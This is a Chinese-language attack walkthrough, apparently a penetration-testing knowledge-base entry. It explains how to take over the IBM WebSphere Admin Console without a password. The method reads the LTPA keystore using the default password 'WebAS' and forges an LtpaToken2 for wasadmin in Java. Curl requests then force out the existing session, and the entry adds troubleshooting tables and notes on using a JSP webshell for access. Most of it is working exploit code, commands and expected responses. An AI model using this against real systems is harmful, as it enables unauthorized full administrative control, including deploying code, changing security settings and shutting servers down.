# WebSphere Admin Console：LTPA keystore 离线重签 LtpaToken2 → 零口令进入 /ibm/console

> 主机名、Cell/Node 名、业务应用名、keystore 路径已按本环境脱敏；真实 key 材料不在本文保留。

## 0. 原理与适用面

WebSphere 的 LTPA（Lightweight Third Party Authentication）是 SSO 令牌体系：服务器用一对密钥（`ltpakeypair_1_private` / `ltpakeypair_1_public`）签 `LtpaToken2`，并用共享密钥 `ltpasecret_1` 派生加密/校验材料。这些材料存放在 profile 的：

```
<PROFILE>\config\cells\<CELL>\nodes\<NODE>\ltpa.jceks
```

该 JCEKS keystore 的 **store 口令在大量部署中是默认值 `WebAS`**（管理员只改了 wasadmin 口令，没改 keystore 口令）。

因此：**只要有文件读取权限 + keystore 口令，就能离线签发任意 uid 的合法 LtpaToken2，完全不需要明文口令。**
Admin Console（`/ibm/console`）认这个 Cookie，等同于已认证主体。

适用面：standalone Cell 或 DMGR 下被同密钥覆盖的 node；只要目标 JVM 信任同一 LTPA 密钥组（`_1_`）。

## 1. 前置条件

1. 已在 WebSphere 落地主机上取得代码执行（任意能读 profile 目录的身份即可）。
   示例通道：目标 Web 应用目录下的 JSP 马，在其 JVM 内用 `HttpURLConnection` 打 `127.0.0.1:9045`，不需要从外部直连 Console。
2. 可读 `<PROFILE>\config\cells\<CELL>\nodes\<NODE>\ltpa.jceks`。
3. keystore store 口令试 `WebAS`；失败再看 `security.xml` / LTPA 配置项。
4. JVM 内可加载 `com.ibm.ws.security.ltpa.LTPAToken2`、`LTPAPrivateKey`、`LTPAPublicKey`。
5. 到 `127.0.0.1:9043/9044/9045`（HTTPS Console）可达，通常仅本机可连。

## 2. 离线重签 Token（JSP/Java 内执行）

```java
KeyStore ks = KeyStore.getInstance("JCEKS", "IBMJCE");
ks.load(new FileInputStream("E:\\Profiles\\<PROFILE>\\config\\cells\\<CELL>\\nodes\\<NODE>\\ltpa.jceks"),
        "WebAS".toCharArray());

// 私钥（用于签名）
java.security.PrivateKey priv = (java.security.PrivateKey) ks.getKey("ltpakeypair_1_private", null);

// ltpasecret_1 的原始字节：从 keystore entry 取出
//   ks.getKey("ltpasecret_1", null) / getEntry(...) 拿 SecretKey，再 getEncoded()
byte[] secret = /* ... */;
LTPAPrivateKey  lpriv = new LTPAPrivateKey(priv);
LTPAPublicKey   lpub  = new LTPAPublicKey(<ltpakeypair_1_public 里的公钥>);

long exp = System.currentTimeMillis() + 8L * 3600 * 1000;   // 8 小时
LTPAToken2 token = new LTPAToken2("wasadmin", exp, secret, lpriv, lpub);
String fake = com.ibm.ws.security.util.Base64.encode(token.getBytes()); // 实测约 280 字符
```

要点：
- uid 写 `wasadmin` 才有管理权限；写普通账号会被拒（见 §5）。
- `_1_` 后缀必须与 secret/keypair 同组；不同 Cell 的密钥组可能不同，取**目标 Console 所在 node** 的 ltpa.jceks。

## 3. 正控三步（curl，HTTPS 用 -k）

### a. 带伪造 Cookie 首探

```bash
curl -k -s -D - -o /dev/null 'https://127.0.0.1:9045/ibm/console/' \
  -H 'Cookie: LtpaToken2=<FAKE>'
```

预期：
```
302
Location: https://127.0.0.1:9045/ibm/console/login.do?action=secure
Set-Cookie: JSESSIONID=0000...:-1
```

### b. 取 loginConflict 页与 hidden csrfid

```bash
curl -k -s 'https://127.0.0.1:9045/ibm/console/login.do?action=secure' \
  -H 'Cookie: LtpaToken2=<FAKE>; JSESSIONID=<上一步>'
```

预期 200 / ~5018B，正文：
```html
<form name="loginConflictForm" method="post" action="/ibm/console/secure/securelogon.do">
  <input type=hidden name='csrfid' value='<随机>'/>
  <input type=radio  name=action value=force checked>
```

> **关键判据**：`loginConflict` = 服务器**已经认识你是 wasadmin**，只是同 ID 已有会话，要求二选一。
> 这不是"未登录"，未登录会直接落到 `logon.jsp`。

### c. force 顶掉冲突会话

```bash
curl -k -s -i 'https://127.0.0.1:9045/ibm/console/secure/securelogon.do' \
  -H 'Cookie: LtpaToken2=<FAKE>; JSESSIONID=<同一>; com.ibm.ws.console.CSRFToken=<若前端要求>' \
  --data 'csrfid=<hidden值>&action=force&submit=Aceptar'
```

预期 200 / ~1459B，`<title>WebSphere Integrated Solutions Console …</title>`，正文命中 `welcome` + `navigation` + `frame`。

## 4. 确认已进入管理台

```bash
# 再 GET 首页（跟随 302 → login.do?csrfid=...&action=secure）
curl -k -s -L 'https://127.0.0.1:9045/ibm/console/' -H 'Cookie: LtpaToken2=<FAKE>; JSESSIONID=...'
```

命中登录**后**的 frameset（不是 loginBox）：
```html
<frameset name="ISCMain" rows="35,*">
  <FRAME src="/ibm/console/secure/isclite/tiles/bannerframe.jsp" name="header">
  <FRAME src="/ibm/console/nsc.do" name="navigation">
  <FRAME src="/ibm/console/navigation.do?wpageid=com.ibm.isclite.welcomeportlet.layoutElement.A&moduleRef=com.ibm.isclite.ISCAdminPortlet" name="detail">
```

```bash
curl -k -s 'https://127.0.0.1:9045/ibm/console/nsc.do' -H 'Cookie: ...'
# → 200 / ~54338B，正文命中 welcome / bienvenid / tareas / aplicaciones /
#   servidores / recursos / seguridad / entorno
```

能读到 `nsc.do` 导航树即证明管理面功能可达（部署应用、改数据源、停机均可从这里进）。
**只读到导航树为止，不要未经授权部署或停机。**

## 5. 阴性对照（必做，否则 302 无法定性）

| 用例 | 预期 |
|---|---|
| 无 Cookie，GET `/ibm/console/` | 302 → `/ibm/console/logon.jsp` |
| 坏 Cookie `LtpaToken2=AAAABBBBCCCCDDDD` | 302 → `/ibm/console/logon.jsp`（同四路径一致）|
| 伪造 uid=`servicetec`（非管理员）| 403 登录页，**不**出现 loginConflict |
| 伪造 uid=`wasadmin` | loginConflict → force → 管理台 frameset |

只有 wasadmin 能过 = 证明是"身份被服务端接受"，而不是"任何 Cookie 都放行"。

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| keystore 加载抛 `IOException: Keystore was tampered` / 密码错 | store 口令不是 `WebAS` | 查 `security.xml` / LTPA 配置；试其他 profile 的默认口令 |
| 好 token 也 302 → logon.jsp | keypair 与 secret 不匹配，或取错 Cell/Node 的 ltpa.jceks | 确认同一 node 目录、`_1_` 同组 |
| 403 | uid 不是管理员 | 用 `wasadmin`，或先枚举管理员 ID |
| 反复 loginConflict | csrfid 没取全 / JSESSIONID 混用 | 严格用同一 JSESSIONID 串完 a→c |
| 连接被拒 | Console 只监听 127.0.0.1 | 在落地机/JVM 内执行，或端口转发 |
| Token 解析异常 | JVM 无 IBMJCE provider | 必须在 WebSphere JVM 内跑，别用外部 OpenJDK |

## 7. 权限边界

进入管理台 = 该 Cell 的 Admin Console 完整管理会话：
- 部署/更新 WAR、装 JSP
- 改数据源、JVM 参数、安全配置
- 停机

即等价 admin 平面接管。验证到 `nsc.do` 导航树即可。

## 8. 与"明文口令"路线的区别

另一条同族路线是：启动/停机脚本里明文写着 `wasadmin -password ...`，直接走 `j_security_check` 登录（见 kb 条目 `websphere-wasadmin-hardcoded-cred-three-cell-console-wsadmin`）。
**本条是零口令路径**：口令轮换、脚本里没明文、甚至不知道口令时，只要 keystore 可读且 store 口令是默认 `WebAS`，照样能进。
两条可互为兜底。